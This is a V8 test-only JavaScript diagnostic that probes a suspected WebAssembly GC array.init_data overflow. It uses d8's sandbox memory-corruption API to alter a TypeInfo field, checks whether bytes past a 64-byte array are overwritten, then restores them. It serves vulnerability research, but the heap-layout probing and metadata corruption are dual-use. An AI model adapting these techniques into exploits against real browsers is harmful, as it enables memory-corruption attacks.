// Isolated test-only diagnostic for the V8 Wasm GC array.init_data
// TypeInfo/physical-stride mismatch candidate.
// Requires d8 built with v8_enable_memory_corruption_api=true plus
// --sandbox-testing --allow-natives-syntax. This is NOT a normal-JS PoC.
// It does not scan heap objects or follow pointers: it snapshots/restores only
// the bytes immediately following one destination WasmArray allocation.

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.MemoryView !== 'function') {
  throw new Error('requires isolated sandbox-testing d8 memory corruption API');
}

// Create the test-only view early so a sandbox failure is localized before
// module construction and tier-up.
const view = new DataView(new Sandbox.MemoryView(0, 0x100000000));
print('MARK view-created');

d8.file.execute('pocs/lib/wasm-module-builder.js');

const builder = new WasmModuleBuilder();
const $i8 = builder.addArray(kWasmI8, {mutability: true});
const $i64 = builder.addArray(kWasmI64, {mutability: true});
const data = Array.from({length: 512}, (_, i) => (0x41 + 29 * i) & 0xff);
const $data = builder.addPassiveDataSegment(data);

builder.addFunction('alloc_i8', makeSig([kWasmI32], [wasmRefType($i8)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i8])
    .exportFunc();
builder.addFunction('alloc_i64', makeSig([kWasmI32], [wasmRefType($i64)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i64])
    .exportFunc();

// array.init_data stack operands, bottom to top:
//   array, array_index, data_segment_offset, length
builder.addFunction(
    'init_i8',
    makeSig([wasmRefType($i8), kWasmI32, kWasmI32, kWasmI32], []))
    .addBody([
      kExprLocalGet, 0,
      kExprLocalGet, 1,
      kExprLocalGet, 2,
      kExprLocalGet, 3,
      kGCPrefix, kExprArrayInitData, $i8, $data,
    ])
    .exportFunc();
builder.addFunction('get_i8',
    makeSig([wasmRefType($i8), kWasmI32], [kWasmI32]))
    .addBody([
      kExprLocalGet, 0, kExprLocalGet, 1, kGCPrefix, kExprArrayGetU, $i8,
    ])
    .exportFunc();
builder.addFunction('set_i8',
    makeSig([wasmRefType($i8), kWasmI32, kWasmI32], []))
    .addBody([
      kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
      kGCPrefix, kExprArraySet, $i8,
    ])
    .exportFunc();

const {alloc_i8, alloc_i64, init_i8, get_i8, set_i8} = builder.instantiate().exports;
const wide = alloc_i64(1);
const guardBefore = alloc_i8(128);
const dst = alloc_i8(64);
const guardAfter = alloc_i8(256);
const SNAP = 192;
// Allocate JS buffers before capturing raw sandbox addresses, avoiding GC after
// the addresses are taken.
const before = new Uint8Array(SNAP);
const changedMask = new Uint8Array(SNAP);

// Baseline: valid Wasm operation and input bytes.
%WasmTierUpFunction(init_i8);
init_i8(dst, 0, 0, 64);
if (get_i8(dst, 0) !== data[0] || get_i8(dst, 63) !== data[63]) {
  throw new Error('control init_data copy mismatch');
}
print('CONTROL_OK: valid i8 array.init_data length=64');

print('MARK before-address-and-metadata');
const addr = Sandbox.getAddressOf(dst);
print('MARK address=' + addr);
// On this x64 build WasmArray header=12 bytes and the aligned 64-byte i8
// payload gives a 76-byte allocation. The payload begins at byte 12.
const size = 12 + ((64 + 3) & ~3);
const dataOffset = 12;
print('MARK object-size=' + size);
// Read metadata only via the documented sandbox-testing object-field helpers.
const mapTagged = Sandbox.readObjectField(dst, 0);
const map = Sandbox.getObjectAt(mapTagged);
print('MARK map-object');
const typeInfoTagged = Sandbox.readObjectField(map, 0x14);
const typeInfo = Sandbox.getObjectAt(typeInfoTagged);
print('MARK typeinfo-object');
const oldElementType = Sandbox.readObjectField(typeInfo, 0x8);
const wideMapTagged = Sandbox.readObjectField(wide, 0);
const wideMap = Sandbox.getObjectAt(wideMapTagged);
const wideTypeInfoTagged = Sandbox.readObjectField(wideMap, 0x14);
const wideTypeInfo = Sandbox.getObjectAt(wideTypeInfoTagged);
const i64ElementType = Sandbox.readObjectField(wideTypeInfo, 0x8);
const strideByte = Sandbox.readObjectField(map, 9, 8);
print('MARK element-types=' + oldElementType + '/' + i64ElementType +
      ' stride=' + strideByte);
if (dataOffset < 0 || strideByte !== 1 || oldElementType === i64ElementType) {
  throw new Error('unexpected layout; refusing diagnostic mutation');
}

const guardAfterAddress = Sandbox.getAddressOf(guardAfter);
if (guardAfterAddress !== addr + size) {
  throw new Error('guard array is not adjacent; refusing to use raw memory window');
}
print('MARK before-guard-snapshot');
for (let i = 0; i < SNAP; i++) before[i] = view.getUint8(guardAfterAddress + 12 + i);
print('MARK guard-snapshot-complete');

// The only corruption is the test-only TypeInfo element-kind field. The Map's
// physical stride remains one byte. The source segment is 512 bytes, so the
// suspected i64-width read is in-bounds while the i8 destination allocation is
// only 64 payload bytes. Use the dedicated test API for the field write.
Sandbox.corruptObjectField(typeInfo, 0x8, i64ElementType, 32);
let operationReturned = false;
try {
  init_i8(dst, 0, 0, 64);
  operationReturned = true;
} finally {
  // Restore metadata before reading/restoring the single bounded destination
  // overrun window. No GC-triggering operations are intentionally performed.
  Sandbox.corruptObjectField(typeInfo, 0x8, oldElementType, 32);
}

let changed = 0;
let sourceTailMatches = 0;
for (let i = 0; i < SNAP; i++) {
  const now = get_i8(guardAfter, i) & 0xff;
  if (now !== before[i]) {
    changed++;
    changedMask[i] = 1;
  }
  // If the helper copied eight bytes per i8 logical element, bytes after the
  // 64-code-unit payload should continue the known segment pattern. We report
  // only a count, never the bytes themselves.
  const sourceIndex = (size - dataOffset) + i;
  if (sourceIndex < data.length && now === data[sourceIndex]) sourceTailMatches++;
}
for (let i = 0; i < SNAP; i++) {
  if (changedMask[i]) {
    // Restore each guard byte using its own valid Wasm array.set operation.
    // The helper copies raw payload bytes; these small old values round-trip.
    set_i8(guardAfter, i, before[i] & 0xff);
  }
}

const metadataRestored =
    Sandbox.readObjectField(typeInfo, 0x8) === oldElementType;
const windowRestored = (() => {
  for (let i = 0; i < SNAP; i++) {
    if (view.getUint8(guardAfterAddress + 12 + i) !== before[i]) return false;
  }
  return true;
})();

print('DIAGNOSTIC version=' + version() +
      ' stride=' + strideByte + ' object_size=' + size +
      ' data_offset=' + dataOffset + ' operation_returned=' + operationReturned +
      ' changed_after_allocation=' + changed +
      ' source_pattern_matches=' + sourceTailMatches +
      ' metadata_restored=' + metadataRestored +
      ' snapshot_restored=' + windowRestored);
if (!metadataRestored || !windowRestored) {
  throw new Error('diagnostic cleanup failed; discard this isolate');
}
if (changed > 0) {
  print('OBSERVED_WRITE_PAST_OBJECT_ALLOCATION (test-only metadata mutation; not normal-JS reachability)');
} else {
  print('NO_OVERFLOW_OBSERVED');
}
